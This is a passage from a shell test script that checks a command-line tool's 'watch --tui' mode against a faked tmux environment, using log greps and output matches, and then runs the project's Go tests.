env TMUX_PANE=%7 FT_PANE=1 FT_WINDOWS=$'1 watch\n2 proj/login-fix' PATH=$tmp/ft:$PATH COBI_NO_COI=1 "$r/bin/cobi" watch --tui >/dev/null 2>&1
check 'grep -q "^tui COBI_BIN=$r/bin/cobi$" "$FAKELOG"' "watch --tui: runs cobi-tui with this cobi"
check '[[ $(grep -c "set -w -t agents:2 @cobi" "$FAKELOG") == 1 && $(grep -c "display-message.* -t %7" "$FAKELOG") == 1 ]]' "watch --tui: the checks run next to the TUI, one round, and end when their pane is gone"
out=$(timeout 2 env PATH=$tmp/ft:$PATH "$r/bin/cobi" watch 2>&1 </dev/null | head -c 4000 || true)
check '[[ $out == *"✻ tasks"* && $out == *login-fix* ]]' "watch by hand keeps the old screen"
# Last: COBI_FIXTURES=1 has rewritten tests/contract/ by now.
(cd "$R" && go test ./...) || { echo "FAIL: go test"; exit 1; }
echo PASS
